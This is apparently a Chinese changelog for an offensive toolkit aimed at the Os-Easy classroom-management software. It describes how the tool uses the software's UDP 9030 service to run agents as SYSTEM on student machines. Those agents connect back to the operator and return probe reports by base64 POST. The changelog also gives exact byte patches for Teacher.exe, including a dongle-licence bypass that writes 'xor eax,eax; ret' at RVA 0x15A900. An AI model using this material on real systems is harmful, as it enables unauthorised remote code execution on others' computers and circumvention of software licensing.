| SYSTEM Agent 的 Python 模式无效 | `auto` 链以 `python` 打头，常撞上 Python 2 或 Store 别名；失败后没有退路，也看不出取的是哪份脚本 | 链改为 `py -3 → python3 → python → PowerShell 兜底`；同时挂 `/agent.py` 与 `/agent.ps1`；下载与下发命令都进会话日志 |

### 未在本环境验证的部分

- **真实 Windows 上的最小化/还原行为**：grab 释放逻辑在 Xvfb 下用 `_release_grab_for_minimize/_restore_grab`
  断言过状态机，但 Win32 窗口管理器与 Tk 的模态交互只能在真机上确认。若仍复现，请记录当时是否开着扫描/输入框。
- **目标机 Python 解释器实际命中哪一个**：本环境只验证了脚本本身可执行（loopback 端到端）、命令链形态与 9030 单包尺寸（537 B）；
  `py -3` 在特定镜像上的可用性取决于目标机安装。会话日志里的「目标机已下载 …」可以反推。
- **中文版 Windows 的真实 ping 文本**：用 GBK 字节构造样本验证了解析路径，未在真机抓取原文。

## 19. 本版修正（1.12.4）

| 现象 | 根因 | 处理 |
|---|---|---|
| SYSTEM Agent 的 Python 模式毫无反应（同一台机器交互式 cmd 里 python 正常） | `kill3.bat` 由 9030 服务以 **SYSTEM** 执行，看到的是系统 PATH；机房 python 多装在用户 `LocalAppData\Programs\Python` 下，只进了用户 PATH，SYSTEM 解析不到 `python` 这个名字。PS 模式不受影响，因为 `powershell` 一定在 System32 | 新增「解释器路径」（绝对路径直接绕开 PATH，`--py-exe` 等价）＋「探测」按钮把 whoami/where/常见目录写进目标机 `C:\Windows\Temp\oe_pyprobe.txt` ＋ 路径持久化到 `~/.oseasy_toolkit/prefs.json` |
| 兜底命令会把杀软拦截点请回来 | Python 模式失败回退 PowerShell 是写死的，而换 Python 模式的动因恰恰是 `SysWOW64\WindowsPowerShell` 被拦 | 改为「失败时回退 PowerShell」复选框，**默认关闭**；仍同时挂载 `/agent.ps1`，需要时才勾 |

### 怎么确认是哪一种（按顺序）

1. 目标端模式选 Python → 点「探测」→ 到目标机打开 `C:\Windows\Temp\oe_pyprobe.txt`；
2. 文件里 `whoami` 应为 `nt authority\system`；
3. 若 `where python` 空、而 `dir` 列出了 `C:\Users\<某用户>\AppData\Local\Programs\Python\Python3xx`，
   把那个 `python.exe` 的绝对路径填进「解释器路径」再投放；
4. 若指向 `...\WindowsApps\python.exe`（Store 版），SYSTEM 下不可用，改装 per-machine Python 或继续用 PS 模式。

### 未在本环境验证的部分

- **SYSTEM 环境下的 PATH 差异**：Linux 上没有「SYSTEM 用户」这回事，`build_py_cmd3(exe=...)` 的命令形态、
  探测命令的字节数与落盘路径都验证过，但 `where python` 在真机 SYSTEM 上下文里的输出只能在目标机上确认。
- **探测命令的 cmd 语法**：`set/where/dir/2^>^&1` 都是内建写法，按 bat 语义（`%%` 双写）没有用到 `for` 循环；
  未在真实 Win10 上跑过这条命令，若 marker 文件里出现语法报错，保留原文即可据此修正。

## 20. 本版修正（1.12.5：目录重构后的验收）

这一版是以重构后的目录结构为新基底，做完一轮完整验收后发布的。

### 修掉的 bug

| 位置 | 现象 | 根因 | 处理 |
|---|---|---|---|
| `app/gui/pages/mmpc9030/tab.py` | 9030 页的 `_refresh / _up_dir / _open_selected / _upload / _mkdir / _delete / _shot / _exec / _hist_up / _hist_down / _preset_pick` 全部 `AttributeError` | 重构把文件与命令操作拆进了 `agent/files.py`、`agent/cmd.py`，但这个兼容门面仍转发给 `AgentPanel`，而 `AgentPanel` 上已经没有这些方法 | 逐条改指真正持有实现的子页；并补齐同类缺失的 `_download / _rename / _copy_to / _copy_remote` |
| `app/cli/teacherfind.py` | 文档字符串仍写「调 platform.teacher_finder」 | 该模块已迁到 `features/discovery/` | 同步注释 |

### 目录迁移对照（1.12.4 → 1.12.5）

| 旧路径 | 新路径 |
|---|---|
| `features/mmpc9030.py` | `features/udp/mmpc9030.py` |
| `features/lisshelper.py` | `features/udp/lisshelper.py` |
| `features/teacher.py` `student.py` `zero_file.py` | `features/proto9003/…` |
| `features/discovery.py`（门面） | `features/discovery/facade.py` |
| `features/scan_cache.py` `arp.py` `arp_lab.py` `teacher_finder.py` | `features/discovery/…` |
| `features/agent_py.py` | `features/agent/templates_py.py` |
| `features/prefs.py` | `features/preferences/settings.py` |
| `platform/livecast.py` `player.py` | `features/screencast/live.py` `player.py` |
| `platform/teacher_finder.py` | `features/discovery/teacher_finder.py` |
| `platform/win/kbdunlock.py` | `platform/win/keyboard_unlock.py` |
| `app/gui/tabs_*.py` + `app/gui/tabs/` | `app/gui/pages/`（每页一个模块，子页进子包） |
| `app/gui/widgets.py` `theme.py` `scan_dialog.py` | `app/gui/common/widgets.py` `style/theme.py` `dialog/scan.py` |
| `app/gui/app.py`（窗口+页签+菜单+状态栏+退出） | `app/gui/app.py` + `app/gui/shell/*` |

### 验收结果

| 门禁 | 结果 |
|---|---|
| `main.py --selftest` | OK |
| `tools/arch_check.py --strict` | 146 模块，0 违规 |
| `tools/check_undefined.py` | 146 模块，0 问题 |
| `tests/smoke.py` | 81 项全部通过 |
| `tests/gui_smoke.py` | 通过（含 Agent 文件/命令/传输、扫描对话框、广播收流） |
| 10 个页签截图 | 与 1.12.4 逐像素一致（差异仅日志时间戳） |

### 未在本环境验证的部分

- **真 Windows 上的 Win32 原生右键菜单**：`popup_menu.py` 走 `CreatePopupMenu + TrackPopupMenu`，
  是重构新增的实现；Linux/Xvfb 只验证了回退分支（`tk.Menu`）。原生分支需要在目标机上点一次右键确认。
- **1.12.4 遗留未验项依旧未验**：SYSTEM 上下文里 python 的解析结果、最小化/还原的真实行为。

## 21. 本版修正（1.12.6：Python 模式诊断加强）

上一版把「SYSTEM 找不到 python」写成了单一原因（装在 `%LOCALAPPDATA%`），这个说法不完整：
**即使 python 装在 `C:\Program Files` 并写进系统 PATH，也同样可能失败**。本版按实际机制拆成三条，
并把探测命令升级到能一次区分它们。

| 机制 | 判据（探测文件里） |
|---|---|
| ① 服务 PATH 是启动时的快照，python 装得比服务晚 | `REG PATH` 有 Python 目录、`ENV PATH` 没有 |
| ② 32 位进程的 WOW64 重定向（`C:\Program Files` → `(x86)`） | `ARCH=x86`、`WOW=AMD64`、`PF` ≠ `PF64` |
| ③ per-user / Store 版安装，只在用户 PATH | `where python` 指向 `%LOCALAPPDATA%` 或 `WindowsApps` |
| ④ AppLocker / WDAC 拦 python.exe | `where python` 有输出，`python -V` 报「拒绝访问」 |

探测命令变化：新增 `PF/PF64/ARCH/WOW` 位数视图、`dir` 改用 `%ProgramW6432%`（真实 64 位目录）、
注册表 `HKLM\SOFTWARE\Python\PythonCore` 安装记录、以及 `ENV PATH` 与 `REG PATH` 两段对照。
整条命令 **518 字节 / payload 585 字节**，仍远小于 9030 单包 1023；并强制**纯 ASCII**
（它会被写进 `.bat` 由 SYSTEM 的 GBK 控制台执行，中文标签有乱码甚至破坏解析的风险）。

### 未在本环境验证的部分

- 探测命令只在验证环境确认了生成结果、ASCII 纯净性与包大小；`reg query` 与 `%ProgramW6432%`
  在真实 Win10 SYSTEM 上下文下的输出需在目标机上确认一次。

## 22. 本版修正（1.12.7：诊断结果自动回传 + 全 ASCII）

### 两个问题的修正

| 问题 | 处理 |
|---|---|
| 上一版的探测把结果写在目标机 `C:\Windows\Temp\oe_pyprobe.txt`，机房里不可能逐台去翻 | 改为**自动回传**：本机起脚本分发 + 报告收集两个服务，目标机用 PowerShell 拉取探测脚本、执行后 base64 POST 回本机；本机自动判读并弹结论窗（结论 + 原始报告 + 复制） |
| bat 里中文必然乱码 | 全部命令与脚本强制**纯 ASCII**，并加了回归测试 `test_all_cmd3_are_ascii`：PS Agent / Python auto / Python 绝对路径 / PowerShell 兜底 / 探测，五种 cmd3 形态逐一断言 |

顺带加固：探测脚本显式 `$wc.Proxy = $null`（机房常配系统代理，回连不能走代理）；
回传时长上限 8 KB（超限返回 400 并丢弃）；失败时会话日志区分「脚本没被下载」与「下载了但没回传」。

### 实现位置

    features/agent/probe.py          探测脚本模板 / PyProbe（脚本分发 + 报告收集）/ interpret 判读
    app/gui/dialog/probe.py          结论对话框（结论 + 原始报告 + 复制）
    app/gui/pages/mmpc9030/agent/tab.py   「探测」按钮：后台执行，不阻塞界面

### 验收

| 门禁 | 结果 |
|---|---|
| `main.py --selftest` | OK |
| `tools/arch_check.py --strict` | 148 模块，0 违规 |
| `tools/check_undefined.py` | 148 模块，0 问题 |
| `tests/smoke.py` | 66 项全部通过（新增「cmd3 全 ASCII」「诊断报告自动回传」「诊断判读表」） |
| `tests/gui_smoke.py` | 通过（新增：探测自动弹结论窗、复制报告内容校验） |

### 未在本环境验证的部分

- **探测脚本本身未在真实 PowerShell 里执行过**：验证环境没有 pwsh/powershell，只验证了脚本生成、
  纯 ASCII、注入的 URL、以及「目标端 POST → 本机收到 → 判读」的闭环（用本机 socket 模拟目标端）。
  首次在 Windows 上使用时，若回传为空，请看会话日志里有没有「目标机已下载 /pyprobe.ps1」：
  有下载说明分发与 PS 执行正常，问题在回连；没有下载说明 PS 那条命令没跑起来。
- 代理变量已置空，但企业级 TLS 拦截/终端防护对回连端口的拦截无法在本机模拟。

## 23. 本版修正（1.12.8：真实 Windows 全链路验收 + 竞态修复）

这一版的结果不是本机推演，而是在 **GitHub Actions 的真实 Windows runner + 真实 MMPC 服务**上跑出来的：

| 阶段 | 结果 | 证据 |
|---|---|---|
| 安装并启动 MMPC 服务 | **通过** | `9030 已监听（2s）`，服务方式启动成功 |
| 9030 寻呼（desktop-type） | **通过** | 回包含 `vdi`，总线可用 |
| PowerShell Agent 全链路 | **通过** | 下载脚本 → 回连 → `whoami` 输出正常 |
| Python 环境诊断 | 首轮失败 | 运行的是旧资产（不含 `--probe`），已更新资产重跑 |
| Python Agent | 首轮失败 → 已修复 | `'NoneType' object has no attribute 'greeting'`，见下 |

### 修掉的 bug：反连后 agent 可能是 None

`listener` 里的顺序原来是「先 `_accepted.set()`，再 `on_agent(...)`」：

    self._accepted.set()        # ← wait() 在这里返回
    self.on_agent(self.agent)   # ← session.agent 才被赋值

于是 `wait()` 返回 True 之后，调用方立刻读 `session.agent` 会拿到 `None`。
本地回环因为时序凑巧没暴露，真实 Windows runner 上一跑就炸。

修法三层：listener **先回调再开闸**（`wait()` 的语义变成「agent 已就绪」）、
`AgentSession.wait()` 兜底从 `listener.agent` 补齐、CLI 取不到时给可读错误而不是 AttributeError。
回归测试：`tests/smoke.py::test_agent_ready_after_wait`。

### 新增 CI 资产（只新增，不改动既有工作流）

| 文件 | 作用 |
|---|---|
| `.github/workflows/probe9030_fullchain.yml` | 新工作流：拉工具箱 release → 装/启 MMPC → 9030 寻呼 → 诊断 → PS/PY Agent → 汇总/留证/清理 |
| `scripts/ci/mmpc_e2e.ps1` | 本地/自建 runner 用的同款编排（分段结论 + 诊断） |
| `scripts/ci/fake_target.py` | 拿不到 MMPC 时的替身：在 9030 上收包并**真的**执行 cmd3 |
| `scripts/ci/push_workflow.sh` | 用环境变量里的令牌推送并可选触发工作流（令牌不进命令行） |

工作流拉取的工具箱来自仓库 release 资产，因此 **CLI 必须先有对应能力**：
本版新增 `agent --probe / --probe-report / --probe-require-ok`，CI 才能在无界面下做诊断。

### 未在本环境验证的部分

- 工作流本身只能在 GitHub 侧验证：本验证环境没有 Windows 与 MMPC，一轮轮跑 Actions 才是唯一途径。
- Python 模式在**真实 SYSTEM + 真实 MMPC** 下的最终结论，取决于重跑结果；本版只修了暴露出来的时序 bug。

## 24. 本版修正（1.12.9：探测脚本语法错误 + CI 语法自检）

### 真实原因：探测脚本里有未闭合的字符串

CI 上 `/pyprobe.ps1` **已经被下载**（1444 字节），却一条结果都不回传。
根因不在网络、不在代理，而是脚本自己：拼接目录列表分隔符时多写了一个双引号——

    -join ';"))      # 实际生成的样子：单引号字符串没闭合
    -join ';'))       # 正确

PowerShell 解析这段直接失败，而 `IEX` 的报错被 cmd 的 stdout 吞掉，
表现为「脚本下发了、什么都没回来」，极难从日志反推。

修法：改正三处分隔符（`DIR_PF64` / `DIR_C` / `REG_INSTALL`），并加两道防护：

| 防护 | 位置 |
|---|---|
| 断言生成脚本不含 `';"`、单引号数量必须成对 | `tests/smoke.py::test_py_probe_roundtrip` |
| `agent --probe-script PATH` 导出脚本 + 工作流用 **PowerShell 官方 Parser** 做语法自检 | CLI + `.github/workflows/probe9030_fullchain.yml` |

以后同类错误在 CI 第一步就会红，不会等到「链路跑完却没结果」。

### 同批验证到的结论（真实 Windows runner + 真实 MMPC）

| 阶段 | 结果 |
|---|---|
| 安装并启动 MMPC 服务 | **通过**，2 秒内 UDP 9030 在听 |
| 9030 寻呼（desktop-type） | **通过**，回包含 vdi |
| PowerShell Agent | **通过**，`HELLO nt authority\system`（确为 SYSTEM） |
| Python Agent（绝对路径解释器） | **通过**，`HELLO runnervmbpeip$` |

顺带证实了 1.12.4 的一个推断：**python 装在哪不是关键，SYSTEM 能不能解析到才是**——
runner 上的 python 在 `C:\hostedtoolcache\...`（既不在 Program Files 也不在用户 PATH），
用 `--py-exe` 给绝对路径后 Python 模式一次成功。

## 25. 本版修正（1.12.10：默认安装目录统一为 Program Files (x86)）

### 事实先摆正

教学系统的服务端/客户端**全是 32 位程序**，默认安装在

```
C:\Program Files (x86)\Os-Easy\os-easy multicast teaching system
```

运维口语里说的「装在 Program Files」指的就是这个目录 —— 32 位进程看到的
`Program Files` 本来就是 `(x86)`。此前程序里把候选目录（64 位路径、`D:` 盘路径）
分别写在三个模块里，默认值的口径不统一，现场容易先命中错误目录。

### 改法：安装位置只留一个定义

新增 `oseasy_toolkit/core/ospaths.py`（core 层，零依赖），作为安装位置的**唯一来源**：

| 常量 / 函数 | 含义 |
|---|---|
| `DEFAULT_INSTALL_DIRS` | 候选目录，顺序即优先级，`(x86)` 在第一位 |
| `PREFERRED_INSTALL_DIR` | 默认目录（= 首选项） |
| `existing_install_dir()` | 现场探测：返回第一个真实存在的；都不存在返回空串 |
| `default_install_dir()` | 界面预填用：永不返回空 |

三个原有消费方全部改为引用同一份对象（不再是三份字面量）：
`features/patch/tables.DEFAULT_DIRS`、`features/discovery/teacher_finder.INSTALL_DIRS`、
`features/screencast/player.INSTALL_DIRS`。

### 界面行为变化

| 场景 | 改前 | 改后 |
|---|---|---|
| 目录存在 | 探测到的第一个候选 | 不变 |
| 目录不存在（Windows） | 回退到**当前工作目录**（看起来像有效目录，其实没有 `Student.exe`） | 预填 `C:\Program Files (x86)\Os-Easy\os-easy multicast teaching system` |
| 非 Windows（开发机） | 当前工作目录 | 不变（保持「打开就能用」） |

### 防回归

`tests/smoke.py::test_default_install_dir` 钉死四条：

1. 首选项必须以 `C:\Program Files (x86)\` 开头；
2. 64 位路径只能排在它后面；
3. 三个消费方与 `ospaths.DEFAULT_INSTALL_DIRS` 必须是**同一个对象**（再写回字面量就红）；
4. `existing_install_dir()` 用注入的 `isdir` 做确定性验证（空 / 命中第二个 / 命中第三个）。

### 验收

| 检查 | 结果 |
|---|---|
| `tools/arch_check.py --strict` | 149 模块，0 违规 |
| `tools/check_undefined.py` | 149 模块，0 问题 |
| `python3 main.py --selftest` | OK |
| `python3 tests/smoke.py` | ALL PASS（含新增用例） |
| `tests/gui_smoke.py` | OK（补丁页/9030/内存补丁/Agent/抓包全过） |

## 26. 本版修正（1.13.0：补丁页交互重做）

### 六项改动

| # | 改动 | 落地位置 |
|---|---|---|
| 1 | 内存 patch 表**移除编号列** | `app/gui/pages/patch/memory.py` 的 `COLS` |
| 2 | 文件 patch 上方「全选可应用」+「全不选」**合并为「全选/反选」** | `patch/tab.py` 动作栏 |
| 3 | 内存 patch **勾选即启用、取消即还原**（不再有「启用选中/还原选中」） | `memory.py::toggle` → `_submit` |
| 4 | 文件 patch 新增**「进程状态」列**；执行前若进程在跑则弹三态提示 | `files.py::_pstate` / `_handle_running` |
| 5 | 内存 patch 新增**「进程状态」列** | `memory.py::tick` |
| 6 | 内存 patch 新增**全局「自动 Patch」勾选框**（在「刷新状态」右边）：勾上即对所有内存补丁生效，进程退出再启动后仍自动重打 | `memory.py::v_auto` + `procwatch.py::plan_tick` |

### 内存 patch 的勾选与自动 Patch

| 元素 | 含义 |
|---|---|
| ☑（勾选列） | 启用开关：勾上立刻打，取消立刻还原 |
| 补丁（列） | 运行时状态：未启用 / 启用中… / 已启用 / 失败 / 待进程启动 / 仅支持 Windows |
| 自动 Patch（底部勾选框） | **全局**：勾上对所有内存补丁生效——进程跑过又退出时不撤销勾选，进程每次启动都重新打，直到取消勾选；不勾时进程退出即撤销勾选（避免下次悄悄改一个已不再关注的进程） |

「状态」列仍然只表示**可定位性**（可定位、可定位 ×N、不可定位），与运行时状态分成两列，互不覆盖。

### 进程观测

新增 `features/patch/procwatch.py`（纯逻辑，无 tkinter、无线程）：

* `snapshot()` 取进程表（Windows 用 `platform.win.process.list_processes`，其它平台返回空）；
* `status_of()` 返回 `运行中 / 未运行 / 未知`。**快照为空时给「未知」而不是「未运行」**，否则 Linux 开发机会把每一行都显示成进程没跑；
* `procs_for_names()` 把模块名反查成进程名（`MainLogic.dll → Teacher.exe`、`StudentLogic.dll → Student.exe`），因为 .dll 没有独立进程；
* `plan_tick(intents, auto, applied, seen, procs)` 是状态机核心，返回四条通道：该打的、该还原的、进程退出导致失效的、该撤销勾选的。

GUI 侧由 `PatchTab` 的看门狗每 2 秒驱动一次（`WATCH_MS = 2000`），同一份快照喂给文件页与内存页；
异常只记前 3 次日志，绝不让轮询把界面带崩。

### 第 4 条的提示不是硬约束

点「应用选中」时若目标进程在跑，弹三态框：

| 选择 | 行为 |
|---|---|
| 是 | `taskkill /F /IM` 结束这些进程，然后继续 |
| 否 | **不结束，直接继续**（文件补丁在进程重启后完全生效） |
| 取消 | 不执行本次操作 |

「还原选中」同样会问一次（还原也算改文件）。

### 验收

| 检查 | 结果 |
|---|---|
| `tools/arch_check.py --strict` | 150 模块，0 违规 |
| `tests/smoke.py` | ALL PASS，新增「内存 patch 自动状态机(进程启停)」6 组边界 |
| `tests/gui_smoke.py` | OK，新增列结构（无编号、有进程状态/自动）、勾选即生效、自动列切换、按钮合并 |
| 界面截图 | 文件表 7 列（含进程状态）、内存表 9 列（无编号、无自动列），底部按钮为「全选/反选｜全部还原｜刷新状态｜☐ 自动 Patch（全部内存补丁）」 |

## 27. 本版修正（1.13.1：内存 patch 补上「消除狗弹窗」）

文件方案里一直有 `nodog_dialog`（消除「未找到加密狗」启动弹窗），内存方案没有对应条目。
本版把运行时版本补上，编号 **⑮**，与文件方案动的是同一个函数：

| 项 | 文件方案 | 内存方案（新增） |
|---|---|---|
| key | `nodog_dialog` | `nodog_dialog_mem` |
| 目标 | Teacher.exe | Teacher.exe |
| 位置 | 锚点 `558bec6aff687f18` | RVA `0x15A900` |
| 写入 | `558bec` 改成 `31c0c3`（`xor eax,eax; ret`） | 同 |
| 生效范围 | 改盘上字节，永久 | 改进程内存，Teacher 重启即失效 |

### 两个必须注意的点

1. **锚点不能带 SEH 立即数**。函数头是 `55 8bec 6aff 68 <imm32>`，那个 imm32 是
   SEH 处理器地址，加载时会被重定位改写（⑧ 当初就栽在这上面：`68 1caf5600` 运行时
   变成 `68 52af5600`）。所以内存锚点只取到 push 操作码为止：`558bec6aff68`。
2. **弹窗发生在启动期**。Teacher 已经在跑时打上，只影响之后的判定；如果弹窗已经弹出来，
   关掉即可，不会再弹。要「彻底不弹」，用文件方案（改盘上字节）更合适；配合内存页新加的
   「自动 Patch」，可以在 Teacher 每次启动后的 2 秒内自动打上，效果接近。

### 附带的两处小改

* `MEM_PATCHES` 在导入期按编号排序（⑥…⑳ 码点连续），后追加的条目不会再跑到列表末尾；
* 内存页表格顺序随之稳定，⑮ 落在 ⑭ 与 ⑯ 之间。

### 验收

| 检查 | 结果 |
|---|---|
| 新增条目规格 | 12 条内存补丁，⑮ rva=0x15A900、anchor=558bec6aff68、orig/new 与文件方案一致 |
| `tests/smoke.py::test_dongle_patch_sites` | 新增断言：内存方案 RVA 必须等于文件锚点所在偏移换算出的 RVA；锚点必须只到 push 操作码 |
| `tests/smoke.py::test_mem_site_rva_matches_anchor` | 全部 12 条（含新条目）RVA→文件偏移处的字节与 anchor/orig 一致 |
| 其余门禁 | arch 150 模块 0 违规、undef 0 问题、selftest OK、smoke ALL PASS、GUI smoke OK |

## 28. 本版特性（1.14.0：所有「自动/周期」的间隔就地可调）

### 原则：间隔放在它控制的那个功能旁边

不做统一设置页 —— 跑到某个功能上去改它自己的节奏才直观。存储与校验仍然集中在一处
（`features/preferences/timing.py` 的 17 项登记表 + `prefs.json` 的 timing 段），
所以换个页面、下次启动都还记着。

| 功能位置 | 输入框 | 键 | 默认 | 取值范围 |
|---|---|---|---|---|
| 补丁页 · 内存 patch 工具条 | 刷新间隔 | `patch.watch_ms` | 2000 ms | 200–60000 |
| 其他页 · 广播画面直连 | 轮询间隔 | `cast.watch_s` | 1 s | 0.1–30 |
| 其他页 · 广播画面直连 | 画面停多久算结束 | `cast.stall_s` | 8 s | 1–120 |
| 学生端页 · 接收按钮旁 | 重连 | `student.reconnect_ms` | 600 ms | 100–60000 |
| 解锁页 · 运行时解锁 | 步骤等待 | `patch.unlock_step_ms` | 500 ms | 50–30000 |
| 解锁页 · 键盘解锁 | 循环周期(毫秒)（原有输入框） | `unlock.interval_ms` | 400 ms | 50–60000 |
| 9003 教师页 | 心跳秒 / 握手间隔 / 广播间隔（原有输入框） | `fake9003.heartbeat_s` / `.handshake_s` / `.broadcast_s` | 5 / 0.05 / 3 | 见表内校验 |
| 抓包页 · 上传 | 间隔(秒)（原有输入框） | `capture.upload_s` | 5 s | 0.2–300 |
| ARP 页 | 间隔秒（原有输入框） | `arp.send_s` | 2 s | 0.05–60 |

后四行原本就是可见的输入框，本版把它们**接进了登记表**：打开页面时显示上次用的值，
确认开跑时把当前值存回去 —— 以前每次都要重填。

### 只有内部节奏、没有界面按钮的几项

任务泵 `pump.tick_ms`(120)、扫描进度 `scan.ui_poll_ms`(120)、抓包刷新
`capture.ui_flush_ms`(200)、找教师 recv `teacher_finder.poll_s`(0.4)、
假教师回放 `fake9003.replay_s`(0.5)、进度条隐藏 `patch.progress_hide_ms`(2500)。
这些是界面内部的节流，摆按钮只会增加噪音；仍可在 `prefs.json` 的 timing 段手工改，
消费方读的就是它。

### 输入框的行为

* 回车或失焦即保存，立刻生效（补丁页的轮询、广播直连的监听都是每轮重新读）；
* 非数字 / 越界：输入框标红 + 页面日志给一句原因，**不弹模态框**，生效值不变；
* 存储被写坏（手改坏了 prefs.json）：一律回退默认值，不抛异常；
* 新增控件 `app/gui/common/interval.py::IntervalField`，一行搞定「标签 + 输入 + 单位 + 校验」。

### 验收

| 检查 | 结果 |
|---|---|
| `tests/smoke.py::test_timing_settings` | 17 项登记自洽（键名单位后缀一致、默认值在范围内）、校验/回退/持久化、6 个消费方实测读到新值 |
| `tests/gui_smoke.py` | 四个页面都找得到就地输入框；补丁页改 900 后 `_watch_ms()` 立刻变 900；非法值只标红不改值 |
| 其余门禁 | arch 152 模块 0 违规、undef 0 问题、selftest OK、smoke ALL PASS、GUI smoke OK |

## 29. 本版修正（1.14.1：全部界面截图重拍）

### 为什么要重拍

`docs/` 里的 11 张图是不同时期截的，最老的一张停在 11 月 17 日 —— 那时候页签还是
「分析/REA」，现在早就是「高级 / 解锁 / 其他」；补丁页也还没有「进程状态」列、
「刷新间隔」和全局「自动 Patch」。图上和程序对不上，比没有图更糟。

### 做了什么

| 项 | 说明 |
|---|---|
| 补齐缺失的生成脚本 | 新增 `tools/dev/shot_pages.py`（9003 教师 / 9030 命令 / 8045 三页，选一条命令让参数与报文正文有内容） |
| 修两个过期脚本 | `shot_scan.py` 的导入路径（`scan_dialog` → `dialog.scan`）、以及它一直只写 `/tmp` 不写 `docs/` 的 bug；顺带改成只截对话框区域，不再把主窗口带进来 |
| 统一画幅 | 全部在 `xvfb-run -s '-screen 0 1500x950x24'` 下生成，尺寸一致 |
| 全部重拍 | teacher / 9030 / 8045 / agent / agent-files / patch / other / capture / scan / advanced / unlock 共 11 张 |

### 截出来的新东西（图上能直接看到的改动）

* 补丁页：文件表多了「进程状态」列；工具条是「全选/反选 | 应用选中 | 还原选中 | 备份全部回滚 | 导出报告」；
  内存 patch 表 9 列（无编号列），底部是「刷新间隔 [2000] ms」与「自动 Patch（全部内存补丁）」；
* 其他页：「自动监听」下一行是「轮询间隔」与「画面停多久算结束」两个就地输入框；
* 解锁页：运行时解锁下面多了「步骤等待 [500] ms」；
* 顶栏页签：`9003 教师 / 9003 学生 / 9030 命令·Agent / 8045 LissHelper / ARP 二层 / 补丁 / 抓包 / 高级 / 解锁 / 其他`。

### 验收

| 检查 | 结果 |
|---|---|
| 图片时间戳 | 11 张全部为本次生成（`ls -la docs/*.png`） |
| 与程序一致 | 逐张对照当前界面勾选/列/按钮，无历史遗留控件 |
| 生成可复现 | `xvfb-run -a -s '-screen 0 1500x950x24' python3 tools/dev/shot_pages.py` 一条命令重出三张 |

## 30. 本版修正（1.14.2：勾选符号不再像叉号）

### 问题

「扫描局域网」窗口左侧第一列，已勾选的行显示的是方括号包一个小写字母 x 的写法，
在等宽列表里读起来就是个叉 —— 像「未选中」「已排除」甚至「错误」，
而实际含义恰恰相反（已选中）。

### 改法

* 符号改成与补丁页一致的 `☑` / `☐`，并在 `dialog/scan.py` 里提成 `SEL_ON` / `SEL_OFF` 常量；
* 勾选列改成居中显示（原来左对齐，符号贴着单元格边缘，更像误加的字符）；
* `docs/screenshot-scan.png` 重拍。

### 全项目审计（其他页面的同类问题）

| 检查对象 | 结论 |
|---|---|
| 所有表格里带勾选列的 | 只有两处：补丁页文件表、补丁页内存表 —— 用的都是 `☑`/`☐`，本来就对 |
| 19 个 `Checkbutton` 的"文字 ↔ 变量"语义 | 全部是"勾上 = 启用该行为"，没有"勾上反而关闭"的反向写法 |
| 日志里的 `✓` / `✗` | 是成功/失败标记（成功绿、失败红），不是勾选框，保留 |
| 计数用的 `×N`（`可定位 ×2`、`运行中 ×2`） | 是乘号表示数量，不是叉号，保留 |

### 防回归

`tests/smoke.py::test_no_cross_mark_checkboxes` 扫 `oseasy_toolkit/app/gui` 下所有源码，
出现方括号勾选写法就失败；同时断言扫描窗的两个符号常量确实是 `☑`/`☐` 且不相等。
（这条测试写好当天就把注释里引用的旧写法抓了出来，说明它确实在起作用。）

### 验收

| 检查 | 结果 |
|---|---|
| `tests/smoke.py` | ALL PASS，新增「勾选符号统一(不用[x])」 |
| `tests/gui_smoke.py` | OK（含扫描对话框开关） |
| 其余门禁 | arch 152 模块 0 违规、undef 0、selftest OK |
| 界面 | 扫描窗勾选列为居中 `☑`/`☐` |

## 31. 本版特性（1.15.0：补丁页重排）

### 之前乱在哪（对照旧截图逐条）

| # | 问题 | 后果 |
|---|---|---|
| 1 | 体检表 7 列 | 「名称」被截成「…改指空桩（不弹窗/不」，「备注」整列被右侧详情压住 |
| 2 | 「备注」每行都写「重启进程/系统后生效」 | 一整列纯噪音，白占 150px |
| 3 | 「类型」独立成列（就三种取值） | 信息量为零，却挤掉名称宽度 |
| 4 | 顶部占 3 行（目录 / 摘要 / 筛选+5 按钮） | 表格被压矮约 40px |
| 5 | 5 个按钮平铺一行 | 看不出主次；「应用选中」和左边的勾选区隔了整个屏宽 |
| 6 | 改单条也要先勾选再跑中间点按钮 | 双击只能看详情，不能直接操作 |
| 7 | 右侧详情固定 9 行高、日志挤成小窗 | 详情常年空着大半，日志频繁滚动 |

### 改法

| 改动 | 位置 |
|---|---|
| 表格压到 5 列：勾选 / 状态 / 进程状态 / 目标 / 涉及文件 | `files.py::_build` |
| 类型并入名称前缀：`[文件]` `[扩展]` `[服务]` | `files.py::KIND_PREFIX` |
| 「涉及文件」只显示首个 + `+N`，完整清单看详情 | `files.py::_files_text` |
| 摘要并入目录行右侧，顶部省一整行 | `tab.py::_build_dir` |
| 动作栏分两组：左「筛选/搜索/全选反选」· 右「应用/还原｜回滚/导出」，中间竖线分隔 | `tab.py::_build_actions` |
| 按钮带计数：`应用选中 (3)`；没勾选时置灰 | `tab.py::_sync_actions` |
| 详情面板下方新增「只改这一条：应用 / 还原」 | `tab.py::_apply_current` |
| 详情 7 行高、权重 1:2 给日志；日志按钮贴底固定 | `tab.py::_build_main` |
| 左右权重 6:4，行高 22（`ttk.Style`，Treeview 没有 rowheight 参数） | `files.py::_build` |
| 内存 patch 工具条分两端：左勾选、右刷新/间隔/自动 | `memory.py::_build` |

### 现在的操作路径

* **改一条**：左表点一下选中 → 右侧「只改这一条 · 应用」。不用勾选、不用横跨屏幕。
* **改一批**：点行勾选（按钮上实时显示 `应用选中 (N)`）→ 点它；或在右组点「应用选中」。
* **看某条细节**：双击行，详情面板给键值 + 说明。

### 验收

| 检查 | 结果 |
|---|---|
| `tests/gui_smoke.py` | OK（勾选、筛选、搜索、全选/反选、内存 patch、单条路径均覆盖） |
| `tests/smoke.py` | ALL PASS |
| arch / undef / selftest | 152 模块 0 违规、0 问题、OK |
| 截图 | `docs/screenshot-patch.png` 已按新布局重拍 |

## 32. 本版修正（1.16.1：补丁页两页对齐 + 页签上移）

### 先纠一个错

把页签挪到顶部、并把「文件 patch」拆成独立子页时，**日志面板跟着文件页走了** ——
内存页只剩一张裸表格，既没有详情也没有日志。两页信息量差这么多，用起来当然别扭。
本次补上，并把两页做成同一套骨架（页签上移也一并包含在本版）。

### 现在两页的结构完全一致

| 区域 | 文件 patch | 内存 patch |
|---|---|---|
| 左：表格 | 5 列（勾选/状态/进程状态/目标/涉及文件） | 9 列（勾选/名称/进程/进程状态/模块/偏移/锚点/状态/补丁） |
| 左：工具条 | 筛选/搜索/全选反选 · 应用/还原/回滚/导出 | 全选反选/全部还原 · 刷新状态/刷新间隔/自动 Patch |
